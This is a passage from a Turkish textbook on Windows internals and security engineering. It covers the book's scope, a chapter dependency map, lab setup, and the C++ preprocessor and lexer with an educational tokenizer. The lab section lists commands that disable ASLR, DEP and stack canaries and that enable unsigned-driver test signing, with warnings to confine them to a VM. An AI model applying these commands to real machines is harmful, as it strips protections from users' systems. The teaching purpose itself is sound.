# BÖLÜM 0: Giriş — Bu Kitap Nedir, Kimin İçindir ve Nasıl Kullanılır

**Yazar:** Berkehan Arda ÖZDEMİR (2250356014)

---

## 0.1 — Kitabın Sözleşmesi

Bu kitap başlamadan önce seninle dürüst bir anlaşma yapmam gerekiyor. Bu bölümü atlamayın — kitaptan ne alacağınızı ve ne alamayacağınızı burada belirliyoruz.

### Bu kitap NEDİR

Bu kitap, **Windows İşletim Sistemi Derinlikleri ve Siber Güvenlik Mühendisliği** odaklı bir uzmanlık hızlandırıcısıdır. C++ dilini bir araç olarak kullanarak, işletim sisteminin iç yapısını anlayan, güvenlik araçları geliştiren ve sistem seviyesinde düşünen bir mühendis yetiştirmeyi hedefler.

### Bu kitap NE DEĞİLDİR

- ❌ Genel amaçlı bir C++ öğretici kitabı değildir
- ❌ Sıfırdan programlama öğretmez (C++ temellerini bildiğinizi varsayar)
- ❌ Linux/ELF/macOS kapsamaz — hedef platform **Windows x64**'tür
- ❌ Bir hacker el kitabı değildir — her saldırı tekniğinin yanında savunma perspektifi verilir

### Okuyucu Profili

Bu kitaptan en çok fayda alacak kişi:

| Özellik | Beklenen Seviye |
|---------|----------------|
| C++ bilgisi | Temel-Orta (değişkenler, sınıflar, pointer'lar, kalıtım, STL) |
| İşletim sistemi bilgisi | Temel (process, thread, dosya sistemi kavramları) |
| Assembly bilgisi | Gerekli değil (Bölüm 3'te öğretilecek) |
| Windows API bilgisi | Gerekli değil (Bölüm 8'de öğretilecek) |
| Siber güvenlik bilgisi | Gerekli değil (kitap boyunca inşa edilecek) |

### Hedef Platform ve Araçlar

```
İşletim Sistemi  : Windows 10/11 (x64)
Derleyici        : MSVC (Visual Studio 2022 Community — ücretsiz)
Debugger         : WinDbg Preview (ücretsiz), x64dbg (ücretsiz)
Kernel Geliştirme: WDK (Windows Driver Kit — ücretsiz)
Test Ortamı      : Hyper-V veya VMware VM (kernel driver testi için)
C++ Standardı    : C++17 (minimum), C++20 (tercih edilen)
```

---

## 0.2 — Kitabın Yapısı

Kitap altı bölüm grubuna (Part) ayrılmıştır. Her Part öncekinin üzerine inşa eder:

```
PART I — Makine Temelleri (Bölüm 1-5)
  "CPU ve derleyici dünyasında nasıl düşünülür"
  Derleme hattı → veri temsili → assembly → stack/calling conv → C++ nesne modeli
  
PART II — Araçlar ve Çevre (Bölüm 6-8)
  "Sisteme nasıl bakılır ve dokunulur"
  Debugging araçları → exception handling → Windows API temelleri

PART III — Windows Internals (Bölüm 9-17)
  "İşletim sisteminin iç organları"
  Mimari model → PE formatı → IAT/EAT → process/thread → NTAPI →
  sanal bellek → kernel driver → NTFS/registry → ağ programlama

PART IV — Modern C++ Mühendisliği (Bölüm 18-22)
  "Sistem kodunu nasıl sağlam yazarsın"
  Concurrency → RAII/smart pointer → templates → move semantics → kriptografi

PART V — Güvenlik Mühendisliği (Bölüm 23-30)
  "Saldırı ve savunma mühendisliği"
  Error handling → EDR/AV mimarisi → evasion → shellcode → rootkit → forensic

PART VI — Capstone (Bölüm 31)
  "Her şeyi birleştir"
  Mini-EDR projesi: PE tarama + process izleme + bellek tarama + 
  hook tespiti + kriptografi + servis mimarisi
```

---

## 0.3 — Bölüm Bağımlılık Haritası

Her bölüm hangi önceki bölüme dayanır ve hangi sonraki bölümleri destekler:

```
Bölüm  Konu                        Ön Koşul              Kilidini Açtığı
─────  ──────────────────────────  ─────────────────────  ───────────────────
 1     Derleme Hattı               (yok)                  3, 5, 10
 2     Veri Temsili                 (yok)                  3, 4, 10, 14
 3     Assembly Temelleri           1, 2                   4, 9, 12, 13
 4     Stack / Calling Convention   2, 3                   7, 9, 12, 15
 5     C++ Nesne Modeli             1, 3, 4                11, 19, 20, 21
 6     Debugging Araçları           3, 4                   Tüm sonraki bölümler
 7     Exception Handling           3, 4                   12, 15
 8     Windows API                  (yok)                  9-17 arası tümü
 9     Windows Mimari Modeli        3, 4, 8                10-17 arası tümü
10     PE Formatı                   2, 3, 9                11, 12
11     IAT/EAT & Dynamic Linking    5, 10                  12, 13
12     Process & Thread             3, 4, 8, 9             13, 14, 15
13     NTAPI & Direct Syscall       3, 9, 11, 12           15
14     Virtual Memory               2, 4, 9                15
15     Kernel Driver                4, 7, 9, 12, 13, 14    —
16     NTFS & Registry              8, 9                   —
17     Networking                   8                      —
18     Concurrency                  4, 8, 12               —
19     Smart Pointer & RAII         5                      Tüm kod kalitesi
20     Template Metaprogramming     5                      —
21     Move Semantics               5, 19                  —
22     Kriptografi                  8, 19                  31
```

> **Nasıl kullanılır:** Bir bölümü okumadan önce "Ön Koşul" sütununu kontrol edin. O bölümleri atlamamış olduğunuzdan emin olun. Eğer atladıysanız, geri dönüp eksik bölümü tamamlayın.

---

## 0.4 — Derleme Ortamı Kurulumu

Kitaptaki tüm kod örneklerini derlemek için standart yapılandırma:

### Visual Studio 2022 Community Kurulumu

```
1. https://visualstudio.microsoft.com/downloads/ → Community (ücretsiz)
2. Workloads sekmesinde seç:
   ✓ Desktop development with C++
   ✓ (İsteğe bağlı) Windows Driver Kit (WDK) — Bölüm 15 için
3. Individual Components:
   ✓ Windows 10/11 SDK (en güncel)
   ✓ C++ ATL
   ✓ C++ CMake tools
```

### Standart Derleme Komutları

Bu kitaptaki her kod örneğinin başında MSVC derleme komutu verilmiştir. Genel şablon:

```batch
:: ═══ Temel derleme (konsol uygulaması) ═══
cl /EHsc /W4 /std:c++17 program.cpp

:: ═══ Debug build (sembol dosyası + optimizasyon kapalı) ═══
cl /EHsc /W4 /std:c++17 /Zi /Od /Fe:program_dbg.exe program.cpp
:: /Zi  = PDB üret
:: /Od  = Optimizasyon kapalı (debug için)

:: ═══ Release build (optimizasyonlu) ═══
cl /EHsc /W4 /std:c++17 /O2 /Fe:program.exe program.cpp
:: /O2  = Tam optimizasyon

:: ═══ Assembly çıktısı üretme ═══
cl /EHsc /W4 /std:c++17 /FA /O2 program.cpp
:: → program.asm dosyası oluşur

:: ═══ SEH + C++ exception birlikte ═══
cl /EHa /W4 /std:c++17 program.cpp
:: /EHa = Asynchronous exception (SEH desteği)

:: ═══ Güvenlik bayrakları (varsayılan açık, ama bilinmeli) ═══
cl /GS /DYNAMICBASE /NXCOMPAT /GUARD:CF program.cpp
:: /GS          = Stack canary
:: /DYNAMICBASE = ASLR
:: /NXCOMPAT    = DEP
:: /GUARD:CF    = Control Flow Guard

:: ═══ Güvenlik KAPALI (test/eğitim amaçlı, normalde YAPMA) ═══
cl /GS- program.cpp
link /DYNAMICBASE:NO /NXCOMPAT:NO program.obj
```

### Linklenecek Yaygın Kütüphaneler

```batch
:: Windows API:        → otomatik (windows.h include et)
:: BCrypt (kripto):    → bcrypt.lib     veya #pragma comment(lib, "bcrypt")
:: DbgHelp (sembol):   → Dbghelp.lib   veya #pragma comment(lib, "Dbghelp")
:: Winsock2 (ağ):      → Ws2_32.lib    veya #pragma comment(lib, "Ws2_32")
:: Advapi32 (registry): → Advapi32.lib veya #pragma comment(lib, "Advapi32")
:: ntdll (NT native):  → ntdll.lib     (WDK gerektirir veya GetProcAddress)
```

### "Developer Command Prompt" Kullanımı

```
Visual Studio 2022 → "x64 Native Tools Command Prompt" açın.
Bu terminal cl.exe, link.exe ve tüm SDK header'larını PATH'e ekler.
Oradan doğrudan cl komutunu çalıştırabilirsiniz.
```

### Lab Ortamı Kurulumu (Bölüm 15+ İçin Zorunlu)

> [!IMPORTANT]
> Aşağıdaki kurulumlar **Bölüm 15 (Kernel Driver)** ve sonrasındaki güvenlik bölümleri için gereklidir. Bölüm 1-14 için Visual Studio 2022 yeterlidir. Ancak bu kurulumu **şimdi yapmanız** önerilir — ihtiyaç anında hazır olsun.

#### Adım 1: WDK (Windows Driver Kit) Kurulumu

```
1. Visual Studio 2022'yi aç → Tools → Get Tools and Features
2. Individual Components sekmesinde ara:
   ✓ "Windows Driver Kit" (WDK)
   ✓ "Spectre-mitigated libs" (WDK gereksinimleri)
3. VEYA: https://learn.microsoft.com/en-us/windows-hardware/drivers/download-the-wdk
   → VS2022'nin SDK sürümüyle eşleşen WDK'yı indir ve kur
4. Doğrulama:
   "x64 Native Tools Command Prompt" aç, yaz:
   > where inf2cat
   Çıktı: C:\Program Files (x86)\Windows Kits\10\bin\...\inf2cat.exe
   → Bu çıktıyı görüyorsan WDK kurulu ✓
```

#### Adım 2: Test VM Oluşturma (Kernel Debug İçin)

```
Neden VM?
  Kernel driver geliştirirken bir hata = MAVİ EKRAN (BSOD).
  Kendi makinende test edersen veri kaybedebilirsin.
  VM'de test et → çökerse snapshot'a dön.

Hyper-V ile (Windows 10/11 Pro/Enterprise):
  1. Windows Features → Hyper-V'yi etkinleştir → Yeniden başlat
  2. Hyper-V Manager → "Quick Create" → Windows 11 Evaluation
  3. VM ayarları:
     - RAM: en az 4 GB
     - CPU: en az 2 çekirdek
     - Network: External Switch (ağ erişimi için)
  4. VM içinde:
     - Visual Studio 2022 Community kur (C++ workload)
     - WDK kur (Adım 1'i tekrarla)
  5. SNAPSHOT AL → "Temiz Kurulum" olarak adlandır

VMware/VirtualBox ile:
  1. Windows 10/11 ISO indir (Microsoft Evaluation Center)
  2. Yeni VM oluştur (4GB RAM, 60GB disk)
  3. Aynı kurulumları yap, snapshot al
```

#### Adım 3: Kernel Debugging Bağlantısı

```
Host (geliştirme makinesi) ile VM arasında kernel debug bağlantısı:

Hyper-V:
  VM'de (Yönetici PowerShell):
  > bcdedit /debug on
  > bcdedit /dbgsettings net hostip:<HOST_IP> port:50000
  > Yeniden başlat

  Host'ta (WinDbg Preview):
  → File → Attach to Kernel → Net
  → Port: 50000, Key: (VM'nin gösterdiği key)
  → "Break" tıkla → kernel seviyesinde debug başlar

VMware (Serial Port):
  1. VM Settings → Add → Serial Port → Named Pipe
     → \\.\pipe\com_debug, "This end is the server"
  2. VM'de: bcdedit /debug on
              bcdedit /dbgsettings serial debugport:1 baudrate:115200
  3. Host'ta WinDbg → File → Attach to Kernel → COM
     → Port: \\.\pipe\com_debug, Baud: 115200

Doğrulama:
  WinDbg'de "lm" yaz → modül listesi geliyorsa bağlantı BAŞARILI ✓
```

#### Adım 4: Test Signing (İmzasız Driver Yükleme)

```
VM'de (Yönetici Command Prompt):

  :: Test modunu aç (imzasız driver yüklemeye izin ver)
  > bcdedit /set testsigning on
  > Yeniden başlat

  Masaüstünde "Test Mode" yazısı görünecek — bu normaldir.

Driver yükleme testi:
  :: Driver'ı kur
  > sc create TestDriver type= kernel start= demand binPath= C:\path\to\driver.sys
  :: Driver'ı başlat
  > sc start TestDriver
  :: Durumu kontrol et
  > sc query TestDriver
  :: Driver'ı kaldır
  > sc stop TestDriver
  > sc delete TestDriver

⚠️ DİKKAT: Test signing'i sadece VM'de açın.
   Ana makinenizde ASLA açmayın — güvenlik zafiyeti oluşturur.
```

#### Adım 5: Ek Araçlar (Önerilen)

```
Sysinternals Suite (zorunlu):
  → https://learn.microsoft.com/en-us/sysinternals/downloads/
  → Process Explorer, Process Monitor, Autoruns, TCPView
  → Tüm suite'i indir, PATH'e ekle

x64dbg (zorunlu):
  → https://x64dbg.com/ → indir ve çıkar
  → Bölüm 3, 6, 7'de yoğun kullanılacak

WinDbg Preview (zorunlu):
  → Microsoft Store'dan ücretsiz indir
  → Bölüm 6, 14, 15'te yoğun kullanılacak

Sysmon (önerilen):
  → Sysinternals Suite içinde
  → Bölüm 28 (Forensics) için gerekli
  → sysmon.exe -accepteula -i → varsayılan config ile kur

PE-bear / CFF Explorer (önerilen):
  → PE dosyalarını görsel incelemek için
  → Bölüm 10'da faydalı

HxD Hex Editor (önerilen):
  → Binary dosyaları hex seviyesinde incelemek için
```

---

## 0.5 — Kitabı Nasıl Kullanmalısın

### Yaklaşım 1: Lineer (Baştan Sona)
Eğer zamanın varsa ve temelden inşa etmek istiyorsan: Bölüm 1'den başla, her bölümü sırayla oku, her mini örneği derle ve çalıştır, her bölüm sonu ödevini yap. Bu yaklaşım en sağlam temeli inşa eder ama en yavaş olanıdır.

### Yaklaşım 2: Problem-Driven (Seçici)
Eğer belirli bir konuda derinleşmek istiyorsan: bağımlılık haritasını (§0.3) kullanarak o konunun ön koşullarını belirle, sadece gerekli bölümleri oku. Örneğin "Kernel Driver yazmak istiyorum" → 3 → 4 → 7 → 8 → 9 → 12 → 13 → 14 → 15.

### Yaklaşım 3: Proje-Driven (En Etkili)
Her Part sonundaki checkpoint projesini hedef al. O projeyi yapmak için gereken bölümleri oku. Projeyi bitirince sonraki Part'a geç. Capstone projesini (Bölüm 31) bitirebiliyorsan, kitabı gerçekten sindirmiş demektir.

---

## 0.6 — Kodlama Kuralları (Bu Kitap Boyunca)

Kitaptaki tüm kod örnekleri şu kurallara uyar:

```
1. Kaynak yönetimi: RAII (Smart Pointer, custom wrapper)
   → Her CloseHandle, VirtualFree, BCryptCloseAlgorithmProvider
     bir destructor'da çağrılır
   → Ama wrapper'ın içinde HANGİ OS çağrısının yapıldığı
     yorum ile her zaman belirtilir (soyutlama = gizleme DEĞİL)

2. Hata yönetimi: Her API çağrısının dönüş değeri kontrol edilir
   → NTSTATUS: NT_SUCCESS() makrosu
   → BOOL: GetLastError() ile detay
   → HANDLE: INVALID_HANDLE_VALUE kontrolü
  
3. Modern C++: En az C++17, tercihen C++20
   → std::string, std::vector, std::array (C dizileri yerine)
   → auto, structured bindings, if constexpr
   → Raw new/delete yok (zorunlu değilse)

4. Güvenlik: Her "saldırı" kodu yanında savunma perspektifi
   → EDR/AV nasıl tespit eder?
   → Nasıl korunulur?
```

---

## 0.7 — Notasyonlar

```
🏘️ Köylü Mantığı  — Karmaşık kavramın günlük hayat analojisi
🔬 Teknik Derinlik — Gerçek mekanizma, struct layout, assembly
📌 Mini Örnek      — Tek kavramı gösteren çalışan kod
🏭 Proje           — Birden fazla kavramı birleştiren büyük kod
📝 Bölüm Sonu      — Ödevler ve checkpoint projeleri

> [!NOTE]      — Ek bilgi, bağlam
> [!TIP]       — Performans ipucu, best practice
> [!IMPORTANT] — Atlanmaması gereken bilgi
> [!WARNING]   — Yaygın hata, dikkat gerektiren durum
> [!CAUTION]   — Undefined Behavior, güvenlik riski, sistem çökme riski
```

---

*Sonraki Bölüm: **Bölüm 1 — Derleme Hattı: Kaynak Koddan Makine Koduna***


# BÖLÜM 1: Derleme Hattının Anatomisi (The Anatomy of the Compilation Pipeline)

**Yazar:** Berkehan Arda ÖZDEMİR (2250356014)

---

> *"Bir bilgisayar mühendisi, derleyiciyi anlamadan kod yazdığını iddia edemez. Derleyici, senin yazdığın insan diline yakın metni, işlemcinin anlayacağı elektrik sinyallerine çeviren tercümandır."*

---

## 1.0 — Giriş: Neden Derleme Hattını Bilmelisin?

Birçok C++ geliştirici, `g++ main.cpp -o main` komutunu çalıştırır ve çıkan binary'yi kullanır. Peki bu komutun arkasında **tam olarak** ne olur? Kaynak kodunuz kaç aşamadan geçer? Her aşamada hangi dönüşümler yapılır? Optimizasyon nerede devreye girer?

Bu soruların cevabını bilmek sizi "kod yazan kişi"den **"sistemi anlayan mühendis"**e dönüştürür. Bu bölümde, bir `.cpp` dosyasının başından sonuna kadar geçtiği **altı kritik aşamayı** atomik düzeyde inceleyeceğiz:

```
Kaynak Kod (.cpp)
    │
    ▼
[1] Önişlemci (Preprocessor)
    │
    ▼
[2] Sözcüksel Analiz (Lexical Analysis / Tokenization)
    │
    ▼
[3] Sözdizimsel & Anlamsal Analiz (Parsing & Semantic Analysis)
    │
    ▼
[4] Ara Temsil Üretimi (LLVM IR Generation)
    │
    ▼
[5] Optimizasyon Geçişleri (Optimization Passes)
    │
    ▼
[6] Makine Kodu Üretimi & Bağlama (Code Generation & Linking)
    │
    ▼
Çalıştırılabilir Dosya (.exe / ELF)
```

---

## 1.1 — Önişlemci (The Preprocessor)

### 🏘️ Köylü Mantığı

Bir yemek tarifi kitabı düşünün. Kitapta şöyle bir not var: *"Béchamel sos için sayfa 42'ye bakınız."* Siz yemeği yapmadan önce, sayfa 42'ye gidip o tarifi alıp ana tarifinizin içine yapıştırıyorsunuz. Böylece tek bir sayfada tüm tarif hazır oluyor.

İşte **önişlemci** tam olarak bunu yapar. `#include` gördüğünde ilgili dosyanın içeriğini alıp yapıştırır. `#define` gördüğünde metin değişikliği yapar. Dikkat edin: **Önişlemci C++ bilmez.** O sadece metin üzerinde çalışan bir "bul-değiştir" motorudur.

### 🔬 Teknik Derinlik

Önişlemci, derleyicinin ilk geçişidir (translation phase 1–4, ISO C++ §5.2). Aslında C++ standardına göre çeviri (translation) **8 aşamada** gerçekleşir. Önişlemci bunların ilk dördünü kapsar:

| Aşama | İşlem | Detay |
|-------|-------|-------|
| **Phase 1** | Fiziksel kaynak karakter eşleme | Kaynak dosyadaki byte'lar, temel karakter setine eşlenir. Trigraph'lar (eski) dönüştürülür. |
| **Phase 2** | Satır ekleme (Line splicing) | `\` ile biten satırlar bir sonraki satırla birleştirilir. |
| **Phase 3** | Tokenization | Kaynak, preprocessing token'lara ve boşluk dizilerine ayrılır. Yorumlar tek bir boşlukla değiştirilir. |
| **Phase 4** | Preprocessing yönergeleri çalıştırma | `#include`, `#define`, `#ifdef` vb. çalıştırılır. Makrolar genişletilir. |

#### 1.1.1 — `#include` Mekanizması

`#include <header>` ile `#include "header"` arasındaki fark kritiktir:

- **`<header>`**: Derleyicinin **system include path**'lerinde aranır. Tipik olarak:
  - MSVC: `C:\Program Files\Microsoft Visual Studio\...\include`
  - GCC: `/usr/include/c++/12/`, `/usr/local/include/`
  
- **`"header"`**: Önce **kaynak dosyanın bulunduğu dizinde** aranır, bulunamazsa system path'lere düşer.

Dahili olarak, önişlemci her `#include` ile karşılaştığında **yeni bir dosyayı açar** ve içeriğini mevcut translation unit'e **satır satır yerleştirir**. Bu recursive bir işlemdir — include edilen dosya da başka dosyaları include edebilir.

```
// Gerçek dünyada ne olur:
// main.cpp = 50 satır
// <iostream> include zinciri = ~28,000 satır (GCC 12)
// Sonuç: Önişlemci çıktısı = ~28,050 satır!
```

Bunu doğrulamak için:

```bash
# GCC ile önişlemci çıktısını görmek:
g++ -E main.cpp -o main.ii

# MSVC ile:
cl /P main.cpp    # main.i dosyası oluşur

# Clang ile:
clang++ -E main.cpp -o main.ii
```

#### 1.1.2 — `#define` ve Makro Genişletme

Makrolar iki türdür:

**Object-like Makrolar:**
```cpp
#define BUFFER_SIZE 4096
#define PI 3.14159265358979323846

int buffer[BUFFER_SIZE];  // Önişlemci sonrası: int buffer[4096];
```

**Function-like Makrolar:**
```cpp
#define MAX(a, b) ((a) > (b) ? (a) : (b))
#define SQUARE(x) ((x) * (x))

int result = MAX(5, 3);        // → ((5) > (3) ? (5) : (3))
int area = SQUARE(2 + 3);      // → ((2 + 3) * (2 + 3)) = 25 ✓
// Parantez olmasaydı: 2 + 3 * 2 + 3 = 11 ✗ (HATA!)
```

> **⚠️ Kritik Uyarı:** Makrolar **metin substitution** yapar, **tip kontrolü yoktur**. Modern C++'ta makrolar yerine `constexpr`, `inline` fonksiyonlar ve `template`'ler tercih edilmelidir. Makrolar sadece **koşullu derleme** (`#ifdef`) ve **include guard** için meşru kullanım alanına sahiptir.

#### 1.1.3 — Variadic Makrolar ve `__VA_ARGS__`

C99/C++11 ile gelen güçlü bir özellik:

```cpp
#define LOG(fmt, ...) printf("[LOG] " fmt "\n", ##__VA_ARGS__)
// ## → __VA_ARGS__ boşsa virgülü de siler (GCC uzantısı)

// C++20 ile:
#define LOG2(fmt, ...) printf("[LOG] " fmt "\n" __VA_OPT__(,) __VA_ARGS__)

LOG("Bağlantı kuruldu");              // → printf("[LOG] Bağlantı kuruldu\n");
LOG("Port: %d, IP: %s", 8080, ip);    // → printf("[LOG] Port: %d, IP: %s\n", 8080, ip);
```

#### 1.1.4 — Koşullu Derleme (Conditional Compilation)

```cpp
#ifdef _WIN32
    #include <windows.h>
    #define PLATFORM_NAME "Windows"
#elif defined(__linux__)
    #include <unistd.h>
    #define PLATFORM_NAME "Linux"
#elif defined(__APPLE__)
    #include <TargetConditionals.h>
    #define PLATFORM_NAME "macOS"
#else
    #error "Desteklenmeyen platform!"
#endif
```

Bu mekanizma, **tek bir kaynak dosyasından** birden fazla platform için kod üretmeyi sağlar. Önişlemci, aktif olmayan dalları **tamamen siler** — derleyici onları asla görmez.

#### 1.1.5 — Include Guard ve `#pragma once`

**Geleneksel Include Guard:**
```cpp
// math_utils.h
#ifndef MATH_UTILS_H_INCLUDED
#define MATH_UTILS_H_INCLUDED

double fast_sqrt(double x);
double fast_inv_sqrt(double x);

#endif // MATH_UTILS_H_INCLUDED
```

**Modern Alternatif:**
```cpp
// math_utils.h
#pragma once   // Derleyiciye özgü, ama tüm büyük derleyiciler destekler (MSVC, GCC, Clang)

double fast_sqrt(double x);
double fast_inv_sqrt(double x);
```

`#pragma once` dosya sistemi düzeyinde çalışır (inode/file identity bazlı). Include guard ise tamamen metin bazlıdır. Symlink durumlarında davranış farklılıkları olabilir.

#### 1.1.6 — Stringification ve Token Pasting

İki güçlü ve az bilinen önişlemci operatörü:

**`#` — Stringification (Metinleştirme):**
```cpp
#define STRINGIFY(x) #x
#define TOSTRING(x) STRINGIFY(x)

#define VERSION_MAJOR 2
#define VERSION_MINOR 5

// #x → argümanı string literal'e çevirir
const char* version = TOSTRING(VERSION_MAJOR) "." TOSTRING(VERSION_MINOR);
// → "2" "." "5" → "2.5" (adjacent string literal concatenation)
```

**`##` — Token Pasting (Token Birleştirme):**
```cpp
#define DECLARE_HANDLER(name) \
    void handle_##name(Event& e) { \
        std::cout << "Handling " #name << std::endl; \
    }

DECLARE_HANDLER(mouse_click)
// Genişler:
// void handle_mouse_click(Event& e) {
//     std::cout << "Handling " "mouse_click" << std::endl;
// }
```

### 🏭 Atölye: Önişlemci Tehlikeleri ve Çözümler

**Problem:** Aşağıdaki makro neden tehlikelidir?

```cpp
#define BAD_SQUARE(x) x * x
int bad = BAD_SQUARE(2 + 3);  // 2 + 3 * 2 + 3 = 11, BEKLENMEDİ!

// Düzeltme 1: Parantezleme
#define GOOD_SQUARE(x) ((x) * (x))
int good = GOOD_SQUARE(2 + 3);  // ((2 + 3) * (2 + 3)) = 25 ✓

// Düzeltme 2 (en iyisi): constexpr
constexpr int safe_square(int x) { return x * x; }
// Derleme zamanında hesaplanır, tip güvenlidir, debug edilebilir.
```

**Problem 2:** Makrolarda çoklu değerlendirme (multiple evaluation):
```cpp
#define MAX(a, b) ((a) > (b) ? (a) : (b))

int x = 5;
int result = MAX(x++, 3);  // ((x++) > (3) ? (x++) : (3))
// x iki kez artırılır! Undefined behavior değil ama BUG!

// Çözüm: inline fonksiyon veya template
template<typename T>
constexpr const T& safe_max(const T& a, const T& b) {
    return (a > b) ? a : b;
}
```

---

## 1.2 — Sözcüksel Analiz (Lexical Analysis / Tokenization)

### 🏘️ Köylü Mantığı

Bir cümleyi okurken beyniniz önce **kelimeleri** ayırır. "Kedi masanın üstünde oturuyor" cümlesini okurken beyniniz: `[Kedi] [masanın] [üstünde] [oturuyor]` şeklinde parçalar. Her kelime bir **anlam birimidir**.

Lexer (sözcüksel analizci) de aynısını yapar: kaynak kodunuzu **token** denilen en küçük anlam birimlerine ayırır. Boşluklar, tablar ve yeni satırlar genellikle atılır (string literal'ler hariç).

### 🔬 Teknik Derinlik

Lexer'ın giriş ve çıkışı:

```
GİRİŞ (karakter akışı):
i n t   m a i n ( ) { r e t u r n   0 ; }

ÇIKIŞ (token akışı):
[KEYWORD:int] [IDENTIFIER:main] [LPAREN] [RPAREN] [LBRACE]
[KEYWORD:return] [INTEGER_LITERAL:0] [SEMICOLON] [RBRACE]
```

#### 1.2.1 — Token Kategorileri

C++'ta tokenlar şu kategorilere ayrılır:

| Kategori | Örnekler | Tanıma Kuralı |
|----------|----------|----------------|
| **Keywords** | `int`, `class`, `return`, `if`, `while`, `constexpr` | Reserved word tablosunda aranır |
| **Identifiers** | `myVariable`, `_count`, `std` | `[a-zA-Z_][a-zA-Z0-9_]*` regex'i |
| **Literals** | `42`, `3.14f`, `"hello"`, `'a'`, `0xFF` | Sayısal/string/karakter desenleri |
| **Operators** | `+`, `-`, `<<`, `->`, `::`, `<=>` | Operatör tablosu (longest match) |
| **Punctuators** | `{`, `}`, `(`, `)`, `;`, `,` | Tek karakter eşleme |

#### 1.2.2 — Longest Match Prensibi (Maximal Munch)

Lexer her zaman **mümkün olan en uzun token**'ı seçer. Bu bazen beklenmedik sonuçlar doğurur:

```cpp
int x = a+++b;
// Lexer bunu şöyle tokenize eder:
// [a] [++] [+] [b]    →   (a++) + b
// [a] [+] [++] [b]    →   DEĞİL! (longest match prensibi)

int y = a++++b;
// [a] [++] [++] [b]   →   Derleme hatası! (a++)++ geçersiz
//                          rvalue'ya ++ uygulanamaz
```

**Tarihsel bir hata — `>>` problemi (C++03 öncesi):**
```cpp
// C++03'te bu bir derleme hatasıydı:
std::vector<std::vector<int>> nested;  // ">>" right-shift olarak tokenize edilirdi!

// Çözüm: boşluk eklemek gerekiyordu:
std::vector<std::vector<int> > nested;  // " >" — iki ayrı '>' tokeni

// C++11 ile bu sorun düzeltildi. Parser artık bağlamdan anlıyor.
```

#### 1.2.3 — DFA (Deterministic Finite Automaton) Tabanlı Tokenization

Lexer'lar genellikle **sonlu durum makineleri** (DFA) ile implement edilir. Bir integer literal tanıma DFA'sı:

```
Başlangıç durumu: S0

S0 --[1-9]--> S1 (decimal integer)
S0 --[0]----> S2 (octal prefix veya hex prefix olabilir)

S1 --[0-9]--> S1 (decimal devam)
S1 --[.]--->  S3 (float başlangıcı)
S1 --[diğer]-> KABUL: INTEGER_LITERAL

S2 --[xX]---> S4 (hex literal)
S2 --[0-7]--> S5 (octal literal)
S2 --[.]--->  S3 (float: 0.xxx)

S3 --[0-9]--> S3 (float devam)
S3 --[fF]---> KABUL: FLOAT_LITERAL
S3 --[eE]---> S6 (scientific notation)
S3 --[diğer]-> KABUL: DOUBLE_LITERAL

S4 --[0-9a-fA-F]--> S4
S4 --[diğer]-------> KABUL: HEX_INTEGER_LITERAL
```

#### 1.2.4 — Clang Lexer Kaynak Kodu İncelemesi

Clang'ın lexer'ı `clang/Lex/Lexer.h` içinde tanımlanır. Her token bir `clang::Token` nesnesidir:

```cpp
// Clang kaynak kodundan basitleştirilmiş yapı:
class Token {
    tok::TokenKind Kind;         // Token türü (enum: ~350+ tür)
    SourceLocation Loc;          // Kaynak koddaki konum (dosya:satır:sütun)
    unsigned UintData;           // Token'a özgü veri (uzunluk bilgisi)
    void *PtrData;              // String literal verileri, identifier bilgileri
    
public:
    tok::TokenKind getKind() const { return Kind; }
    SourceLocation getLocation() const { return Loc; }
    unsigned getLength() const { return UintData; }
    
    bool is(tok::TokenKind K) const { return Kind == K; }
    bool isNot(tok::TokenKind K) const { return Kind != K; }
    bool isOneOf(tok::TokenKind K1, tok::TokenKind K2) const {
        return is(K1) || is(K2);
    }
};
```

`SourceLocation` yapısı, hata mesajlarında dosya adı ve satır numarası göstermek için kullanılır. Bu, derleme hatalarında gördüğünüz `main.cpp:15:8: error: ...` bilgisinin kaynağıdır.

### 🏭 Atölye: Minimal Bir Lexer Yazalım

```cpp
// mini_lexer.cpp — Eğitim amaçlı basit bir C++ tokenizer
// Derleme: g++ -std=c++17 -O2 mini_lexer.cpp -o mini_lexer
#include <iostream>
#include <string>
#include <vector>
#include <cctype>
#include <unordered_set>

enum class TokenType {
    KEYWORD, IDENTIFIER, INTEGER_LITERAL, FLOAT_LITERAL,
    STRING_LITERAL, OPERATOR, PUNCTUATOR, END_OF_FILE, UNKNOWN
};

struct Token {
    TokenType type;
    std::string value;
    int line;
    int column;
    
    const char* type_name() const {
        switch (type) {
            case TokenType::KEYWORD:         return "KEYWORD";
            case TokenType::IDENTIFIER:      return "IDENT";
            case TokenType::INTEGER_LITERAL: return "INT_LIT";
            case TokenType::FLOAT_LITERAL:   return "FLT_LIT";
            case TokenType::STRING_LITERAL:  return "STR_LIT";
            case TokenType::OPERATOR:        return "OP";
            case TokenType::PUNCTUATOR:      return "PUNCT";
            case TokenType::END_OF_FILE:     return "EOF";
            default:                         return "???";
        }
    }
};

class Lexer {
    std::string src_;
    size_t pos_ = 0;
    int line_ = 1, col_ = 1;
    
    inline static const std::unordered_set<std::string> kw_ = {
        "int","float","double","char","void","bool","if","else","while",
        "for","return","class","struct","const","constexpr","static",
        "inline","namespace","template","typename","auto","nullptr",
        "new","delete","virtual","override","using","public","private"
    };
    
    char peek() const { return pos_ < src_.size() ? src_[pos_] : '\0'; }
    char peek_next() const { return pos_+1 < src_.size() ? src_[pos_+1] : '\0'; }
    
    char advance() {
        char c = src_[pos_++];
        if (c == '\n') { line_++; col_ = 1; } else { col_++; }
        return c;
    }
    
    void skip_ws_and_comments() {
        while (pos_ < src_.size()) {
            if (std::isspace(peek())) { advance(); continue; }
            if (peek() == '/' && peek_next() == '/') {
                while (pos_ < src_.size() && peek() != '\n') advance();
                continue;
            }
            if (peek() == '/' && peek_next() == '*') {
                advance(); advance();
                while (pos_ + 1 < src_.size()) {
                    if (peek() == '*' && peek_next() == '/') {
                        advance(); advance(); break;
                    }
                    advance();
                }
                continue;
            }
            break;
        }
    }

public:
    explicit Lexer(std::string src) : src_(std::move(src)) {}
    
    std::vector<Token> tokenize() {
        std::vector<Token> tokens;
        
        while (pos_ < src_.size()) {
            skip_ws_and_comments();
            if (pos_ >= src_.size()) break;
            
            int sl = line_, sc = col_;
            char c = peek();
            
            // Sayılar
            if (std::isdigit(c)) {
                std::string num;
                bool is_float = false;
                if (c == '0' && (peek_next() == 'x' || peek_next() == 'X')) {
                    num += advance(); num += advance();
                    while (std::isxdigit(peek())) num += advance();
                } else {
                    while (std::isdigit(peek())) num += advance();
                    if (peek() == '.' && std::isdigit(peek_next())) {
